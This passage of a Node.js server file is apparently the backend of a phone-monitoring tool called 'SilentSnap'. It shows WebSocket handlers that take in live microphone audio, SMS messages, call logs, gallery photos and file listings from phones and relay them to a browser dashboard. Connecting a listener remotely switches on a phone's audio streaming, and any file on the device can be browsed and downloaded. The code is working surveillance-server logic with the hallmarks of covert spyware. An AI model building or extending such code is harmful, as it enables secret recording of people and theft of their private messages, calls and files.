          liveAudioStats.lastRms = pcmStats.rms;
          if (pcmStats.peak > liveAudioStats.maxPeak) liveAudioStats.maxPeak = pcmStats.peak;
          if (pcmStats.isSilent) liveAudioStats.silentChunks += 1;
          else liveAudioStats.nonZeroChunks += 1;

          const devStat = liveAudioStats.byDevice[devId] || {
            chunks: 0,
            lastBytes: 0,
            lastTime: 0,
            lastPeak: 0,
            lastRms: 0,
            maxPeak: 0,
            silentChunks: 0,
            nonZeroChunks: 0,
            wsClientsSent: 0,
            sseClientsSent: 0,
            wsDroppedBackpressure: 0
          };
          devStat.chunks += 1;
          devStat.lastBytes = pcmBuf.length;
          devStat.lastTime = now;
          devStat.lastPeak = pcmStats.peak;
          devStat.lastRms = pcmStats.rms;
          if (pcmStats.peak > devStat.maxPeak) devStat.maxPeak = pcmStats.peak;
          if (pcmStats.isSilent) devStat.silentChunks += 1;
          else devStat.nonZeroChunks += 1;
          liveAudioStats.byDevice[devId] = devStat;

          // Relay binary PCM to targeted web clients (drop if client has huge backpressure)
          const devClients = clientAudioSockets[devId];
          if (devClients && devClients.size > 0) {
            devClients.forEach(client => {
              if (client.readyState === WebSocket.OPEN) {
                if (client.bufferedAmount < 65536) {
                  try {
                    client.send(pcmBuf, { binary: true });
                    liveAudioStats.wsClientsSent += 1;
                    devStat.wsClientsSent += 1;
                  } catch (_) {}
                } else {
                  liveAudioStats.wsDroppedBackpressure += 1;
                  devStat.wsDroppedBackpressure += 1;
                }
              }
            });
          }

          // Relay binary PCM to global ('all') web clients
          const allClients = clientAudioSockets['__global__'];
          if (allClients && allClients.size > 0) {
            allClients.forEach(client => {
              if (client.readyState === WebSocket.OPEN) {
                if (client.bufferedAmount < 65536) {
                  try {
                    client.send(pcmBuf, { binary: true });
                    liveAudioStats.wsClientsSent += 1;
                    devStat.wsClientsSent += 1;
                  } catch (_) {}
                } else {
                  liveAudioStats.wsDroppedBackpressure += 1;
                  devStat.wsDroppedBackpressure += 1;
                }
              }
            });
          }

          // Also feed SSE fallback listeners only when someone is actually subscribed
          const devSse = liveAudioListeners[devId];
          const globalSse = liveAudioListeners['__global__'];
          if ((devSse && devSse.length > 0) || (globalSse && globalSse.length > 0)) {
            const payload = {
              audio: pcmBuf.toString('base64'),
              sampleRate: 16000,
              deviceId: devId,
              timestamp: now
            };
            if (devSse && devSse.length > 0) {
              devSse.forEach(listener => {
                try {
                  listener(payload);
                  liveAudioStats.sseClientsSent += 1;
                  devStat.sseClientsSent += 1;
                } catch (_) {}
              });
            }
            if (globalSse && globalSse.length > 0) {
              globalSse.forEach(listener => {
                try {
                  listener(payload);
                  liveAudioStats.sseClientsSent += 1;
                  devStat.sseClientsSent += 1;
                } catch (_) {}
              });
            }
          }
        }
      });

      ws.on('error', (err) => {
        console.warn(`[SilentSnap WS] 📱 Phone socket error (${devId}):`, err.message);
      });

      ws.on('close', () => {
        if (phoneAudioSockets[devId] === ws) {
          delete phoneAudioSockets[devId];
          console.log(`[SilentSnap WS] 📱 Phone audio stream disconnected: ${devId}`);
          notifyAudioClients(devId, { type: 'phone_status', deviceId: devId, connected: false });
        }
      });

      return;
    }

    // 2. Browser Client Listener (Receives raw binary PCM)
    if (pathname === '/ws/audio/client') {
      ws.isClient = true;
      ws.targetDevice = deviceId;
      ws.isAlive = true;
      ws.on('pong', () => { ws.isAlive = true; });
      ws.on('message', () => { ws.isAlive = true; });

      const listenerKey = (deviceId === 'all') ? '__global__' : deviceId;
      if (!clientAudioSockets[listenerKey]) {
        clientAudioSockets[listenerKey] = new Set();
      }
      clientAudioSockets[listenerKey].add(ws);
      cancelPendingAudioStop(deviceId);
      console.log(`[SilentSnap WS] 🌐 Browser audio listener connected: target=${deviceId}`);

      const connectedPhones = getConnectedAudioPhoneIds(deviceId);
      // Send initial connection confirmation with live phone status
      try {
        ws.send(JSON.stringify({
          type: 'ready',
          target: deviceId,
          sampleRate: 16000,
          phoneConnected: connectedPhones.length > 0,
          phoneDeviceIds: connectedPhones
        }));
      } catch (_) {}

      // Automatically tell phone to start streaming audio (deduplicated)
      queueLiveAudioCommand(deviceId, 'live_audio_start');

      ws.on('error', (err) => {
        console.warn(`[SilentSnap WS] 🌐 Browser client socket error (${deviceId}):`, err.message);
      });

      ws.on('close', () => {
        if (clientAudioSockets[listenerKey]) {
          clientAudioSockets[listenerKey].delete(ws);
        }
        scheduleAudioStopIfIdle(deviceId);
        console.log(`[SilentSnap WS] 🌐 Browser audio listener disconnected: target=${deviceId}`);
      });

      return;
    }

    // 3. Phone SMS / Inbox Source (Streams real-time SMS and inbox updates)
    if (pathname === '/ws/inbox/phone') {
      const devId = (deviceId === 'all') ? 'default_device' : deviceId;
      ws.isPhone = true;
      ws.deviceId = devId;
      phoneInboxSockets[devId] = ws;
      console.log(`[SilentSnap WS] 💬 Phone inbox stream connected: ${devId}`);

      ws.on('message', (data, isBinary) => {
        try {
          const str = isBinary ? data.toString('utf8') : data.toString();
          const parsed = JSON.parse(str);
          const now = Date.now();
          if (devices[devId]) {
            devices[devId].lastSeen = now;
          }

          if (parsed.type === 'new_sms' && parsed.message) {
            saveInboxMessageInMemory(devId, parsed.message);
            broadcastInboxMessage(devId, parsed.message);
            console.log(`[SilentSnap WS Inbox] 📩 [${devId}] New SMS from ${parsed.message.sender}: ${parsed.message.body?.substring(0, 40)}...`);
          } else if (parsed.type === 'sync_inbox' && Array.isArray(parsed.messages)) {
            parsed.messages.forEach(m => saveInboxMessageInMemory(devId, m));
            broadcastInboxSync(devId, parsed.messages);
            console.log(`[SilentSnap WS Inbox] 🔄 [${devId}] Synced ${parsed.messages.length} messages`);
          }
        } catch (e) {
          console.warn(`[SilentSnap WS Inbox] Parse error from ${devId}:`, e.message);
        }
      });

      ws.on('error', (err) => {
        console.warn(`[SilentSnap WS] 💬 Phone inbox socket error (${devId}):`, err.message);
      });

      ws.on('close', () => {
        if (phoneInboxSockets[devId] === ws) {
          delete phoneInboxSockets[devId];
          console.log(`[SilentSnap WS] 💬 Phone inbox stream disconnected: ${devId}`);
        }
      });

      return;
    }

    // 4. Browser Client Inbox Listener (Receives real-time SMS stream)
    if (pathname === '/ws/inbox/client') {
      ws.isClient = true;
      ws.targetDevice = deviceId;
      const listenerKey = (deviceId === 'all') ? '__global__' : deviceId;
      if (!clientInboxSockets[listenerKey]) {
        clientInboxSockets[listenerKey] = new Set();
      }
      clientInboxSockets[listenerKey].add(ws);
      console.log(`[SilentSnap WS] 💬 Browser inbox listener connected: target=${deviceId}`);

      // Send current in-memory messages immediately upon connection
      let initialList = [];
      if (deviceId && deviceId !== 'all') {
        initialList = [...(deviceInboxMessages[deviceId] || [])];
      } else {
        Object.keys(deviceInboxMessages).forEach(id => {
          initialList.push(...deviceInboxMessages[id]);
        });
      }
      initialList.sort((a, b) => (b.ts || 0) - (a.ts || 0));

      try {
        ws.send(JSON.stringify({
          type: 'initial',
          target: deviceId,
          messages: initialList
        }));
      } catch (_) {}

      ws.on('error', (err) => {
        console.warn(`[SilentSnap WS] 💬 Browser inbox socket error (${deviceId}):`, err.message);
      });

      ws.on('close', () => {
        if (clientInboxSockets[listenerKey]) {
          clientInboxSockets[listenerKey].delete(ws);
        }
        console.log(`[SilentSnap WS] 💬 Browser inbox listener disconnected: target=${deviceId}`);
      });

      return;
    }

    // 5. Phone Call Logs Stream (Streams real-time call updates & syncs)
    if (pathname === '/ws/calllog/phone') {
      const devId = (deviceId === 'all') ? 'default_device' : deviceId;
      ws.isPhone = true;
      ws.deviceId = devId;
      phoneCallLogSockets[devId] = ws;
      console.log(`[SilentSnap WS] 📞 Phone CallLog stream connected: ${devId}`);

      ws.on('message', (data, isBinary) => {
        try {
          const str = isBinary ? data.toString('utf8') : data.toString();
          const parsed = JSON.parse(str);
          const now = Date.now();
          if (devices[devId]) {
            devices[devId].lastSeen = now;
          }

          if (parsed.type === 'new_call' && parsed.call) {
            saveCallRecordInMemory(devId, parsed.call);
            broadcastCallRecord(devId, parsed.call);
            console.log(`[SilentSnap WS Calls] 📞 [${devId}] New call ${parsed.call.type} with ${parsed.call.number}`);
          } else if (parsed.type === 'sync_call_logs' && Array.isArray(parsed.calls)) {
            parsed.calls.forEach(c => saveCallRecordInMemory(devId, c));
            broadcastCallLogsSync(devId, parsed.calls, parsed.permissionGranted);
            console.log(`[SilentSnap WS Calls] 🔄 [${devId}] Synced ${parsed.calls.length} call logs (permissionGranted=${parsed.permissionGranted})`);
          }
        } catch (e) {
          console.warn(`[SilentSnap WS Calls] Parse error from ${devId}:`, e.message);
        }
      });

      ws.on('error', (err) => {
        console.warn(`[SilentSnap WS] 📞 Phone CallLog socket error (${devId}):`, err.message);
      });

      ws.on('close', () => {
        if (phoneCallLogSockets[devId] === ws) {
          delete phoneCallLogSockets[devId];
          console.log(`[SilentSnap WS] 📞 Phone CallLog stream disconnected: ${devId}`);
        }
      });

      return;
    }

    // 6. Browser Client Call Logs Listener (Receives real-time call log stream)
    if (pathname === '/ws/calllog/client') {
      ws.isClient = true;
      ws.targetDevice = deviceId;
      const listenerKey = (deviceId === 'all') ? '__global__' : deviceId;
      if (!clientCallLogSockets[listenerKey]) {
        clientCallLogSockets[listenerKey] = new Set();
      }
      clientCallLogSockets[listenerKey].add(ws);
      console.log(`[SilentSnap WS] 📞 Browser CallLog listener connected: target=${deviceId}`);

      // Send current in-memory call logs immediately upon connection
      let initialList = [];
      if (deviceId && deviceId !== 'all') {
        initialList = [...(deviceCallLogs[deviceId] || [])];
      } else {
        Object.keys(deviceCallLogs).forEach(id => {
          initialList.push(...deviceCallLogs[id]);
        });
      }
      initialList.sort((a, b) => (b.date || 0) - (a.date || 0));

      try {
        ws.send(JSON.stringify({
          type: 'initial',
          target: deviceId,
          calls: initialList
        }));
      } catch (_) {}

      ws.on('error', (err) => {
        console.warn(`[SilentSnap WS] 📞 Browser CallLog socket error (${deviceId}):`, err.message);
      });

      ws.on('close', () => {
        if (clientCallLogSockets[listenerKey]) {
          clientCallLogSockets[listenerKey].delete(ws);
        }
        console.log(`[SilentSnap WS] 📞 Browser CallLog listener disconnected: target=${deviceId}`);
      });

      return;
    }

    // 7. Phone Files & Gallery Stream (Streams device photos & file system)
    if (pathname === '/ws/files/phone') {
      const devId = (deviceId === 'all') ? 'default_device' : deviceId;
      ws.isPhone = true;
      ws.deviceId = devId;
      phoneFileSockets[devId] = ws;
      console.log(`[SilentSnap WS] 📁 Phone Files & Gallery stream connected: ${devId}`);

      ws.on('message', (data, isBinary) => {
        try {
          const str = isBinary ? data.toString('utf8') : data.toString();
          const parsed = JSON.parse(str);
          const now = Date.now();
          if (devices[devId]) devices[devId].lastSeen = now;

          if (parsed.type === 'gallery_sync') {
            saveGalleryPhotosInMemory(devId, parsed.photos);
            broadcastGallerySync(devId, parsed.photos, parsed.permissionGranted);
            console.log(`[SilentSnap WS Gallery] 📸 [${devId}] Synced ${parsed.photos?.length || 0} device photos`);
          } else if (parsed.type === 'browse_result') {
            if (!deviceBrowsedDirs[devId]) deviceBrowsedDirs[devId] = {};
            deviceBrowsedDirs[devId][parsed.currentPath] = parsed;
            broadcastBrowseResult(devId, parsed);
            console.log(`[SilentSnap WS Files] 🗂️ [${devId}] Browsed: ${parsed.currentPath} (${parsed.count || 0} items)`);
          } else if (parsed.type === 'file_data') {
            if (parsed.requestId && pendingFileRequests[parsed.requestId]) {
              const pending = pendingFileRequests[parsed.requestId];
              clearTimeout(pending.timeout);
              delete pendingFileRequests[parsed.requestId];
              const buf = Buffer.from(parsed.dataBase64, 'base64');
              pending.res.setHeader('Content-Disposition', `attachment; filename="${parsed.fileName || 'file'}"`);
              pending.res.setHeader('Content-Type', 'application/octet-stream');
              pending.res.send(buf);
            }
            // Relay to client WebSockets
            const payload = JSON.stringify(parsed);
            const clients = clientFileSockets[devId];
            if (clients) clients.forEach(c => { if (c.readyState === WebSocket.OPEN) try { c.send(payload); } catch (_) {} });
            const allClients = clientFileSockets['__global__'];
            if (allClients) allClients.forEach(c => { if (c.readyState === WebSocket.OPEN) try { c.send(payload); } catch (_) {} });
          } else if (parsed.type === 'thumbnail_data' || parsed.type === 'file_error') {
            const payload = JSON.stringify(parsed);
            const clients = clientFileSockets[devId];
            if (clients) clients.forEach(c => { if (c.readyState === WebSocket.OPEN) try { c.send(payload); } catch (_) {} });
            const allClients = clientFileSockets['__global__'];
            if (allClients) allClients.forEach(c => { if (c.readyState === WebSocket.OPEN) try { c.send(payload); } catch (_) {} });
          }
        } catch (e) {
          console.warn(`[SilentSnap WS Files] Parse error from ${devId}:`, e.message);
        }
      });

      ws.on('error', (err) => {
        console.warn(`[SilentSnap WS] 📁 Phone Files socket error (${devId}):`, err.message);
      });

      ws.on('close', () => {
        if (phoneFileSockets[devId] === ws) {
          delete phoneFileSockets[devId];
          console.log(`[SilentSnap WS] 📁 Phone Files stream disconnected: ${devId}`);
        }
      });

      return;
    }

    // 8. Browser Client Files & Gallery Listener
    if (pathname === '/ws/files/client') {
      ws.isClient = true;
      ws.targetDevice = deviceId;
      const listenerKey = (deviceId === 'all') ? '__global__' : deviceId;
      if (!clientFileSockets[listenerKey]) {
        clientFileSockets[listenerKey] = new Set();
      }
      clientFileSockets[listenerKey].add(ws);
      console.log(`[SilentSnap WS] 📁 Browser Files & Gallery listener connected: target=${deviceId}`);

      // Send initial gallery photos and cached browse info immediately upon connection
      let initialPhotos = [];
      if (deviceId && deviceId !== 'all') {
        initialPhotos = [...(deviceGalleryPhotos[deviceId] || [])];
      } else {
        Object.keys(deviceGalleryPhotos).forEach(id => {
          initialPhotos.push(...deviceGalleryPhotos[id]);
        });
      }

      try {
        ws.send(JSON.stringify({
          type: 'initial',
          target: deviceId,
          photos: initialPhotos
        }));
      } catch (_) {}

      // Handle client requests (forwarding to phone)
      ws.on('message', (data) => {
        try {
          const parsed = JSON.parse(data.toString());
          const targetDev = (parsed.deviceId && parsed.deviceId !== 'all') ? parsed.deviceId : (deviceId !== 'all' ? deviceId : (Object.keys(phoneFileSockets)[0] || Object.keys(devices)[0]));
          if (targetDev && phoneFileSockets[targetDev] && phoneFileSockets[targetDev].readyState === WebSocket.OPEN) {
            phoneFileSockets[targetDev].send(JSON.stringify(parsed));
          } else if (targetDev && devices[targetDev]) {
            // Queue for phone HTTP polling delivery
            if (parsed.action === 'sync_gallery') {
              devices[targetDev].commandQueue.push('sync_gallery');
            } else if (parsed.action === 'browse') {
              devices[targetDev].commandQueue.push({ command: 'browse_files', path: parsed.path || '', requestId: parsed.requestId });
            } else if (parsed.action === 'download_file') {
              devices[targetDev].commandQueue.push({ command: 'download_file', path: parsed.path || '', mediaId: parsed.mediaId, requestId: parsed.requestId });
            }
          } else {
            ws.send(JSON.stringify({ type: 'file_error', error: 'Target device is offline or not registered' }));
            return;
          }
        } catch (e) {
          console.warn('[SilentSnap WS Files Client] Error handling client command:', e.message);
        }
      });

      ws.on('error', (err) => {
        console.warn(`[SilentSnap WS] 📁 Browser Files socket error (${deviceId}):`, err.message);
      });

      ws.on('close', () => {
        if (clientFileSockets[listenerKey]) {
          clientFileSockets[listenerKey].delete(ws);
        }
        console.log(`[SilentSnap WS] 📁 Browser Files listener disconnected: target=${deviceId}`);
      });

      return;
    }

    // Unknown endpoint
    ws.close(1002, 'Unknown endpoint');
  } catch (e) {
    console.error('[SilentSnap WS] Connection error:', e);
    try { ws.close(1011, 'Internal error'); } catch (_) {}
  }
});

wss.on('error', (err) => {
  console.warn('[SilentSnap WSS] WebSocketServer error:', err.message);
});

// Keepalive ping/pong for live audio WebSockets to prevent silent proxy disconnects & zombie sockets
const audioWsKeepaliveTimer = setInterval(() => {
  const pingSocket = (ws) => {
    if (!ws || ws.readyState !== WebSocket.OPEN) return;
    if (ws.isAlive === false) {
      try { ws.terminate(); } catch (_) {}
      return;
    }
    ws.isAlive = false;
    try { ws.ping(); } catch (_) {}
  };
  Object.values(phoneAudioSockets).forEach(pingSocket);
  Object.values(clientAudioSockets).forEach((set) => {
    if (set) set.forEach(pingSocket);
  });
}, 20000);
if (typeof audioWsKeepaliveTimer.unref === 'function') audioWsKeepaliveTimer.unref();

// Guard against any unhandled rejections or crashes
process.on('uncaughtException', (err) => {
  console.error('[SilentSnap Safe Guard] Uncaught Exception:', err.message);
});

process.on('unhandledRejection', (reason) => {
  console.warn('[SilentSnap Safe Guard] Unhandled Rejection:', reason);
});

server.listen(PORT, () => {
  console.log(`================================================`);
  console.log(`🚀 SilentSnap Multi-Device Backend (HTTP & WS) is running!`);
  console.log(`🌐 Web Dashboard: http://localhost:${PORT}`);
  console.log(`📁 Private Storage: ${STORAGE_DIR}`);
  console.log(`📁 Meetings Vault:  ${MEETINGS_DIR}`);
  console.log(`📱 Phone Poll Endpoint: http://localhost:${PORT}/api/phone/poll`);
  console.log(`🎙️ WebSocket Audio URL: ws://localhost:${PORT}/ws/audio`);
  console.log(`================================================`);
});
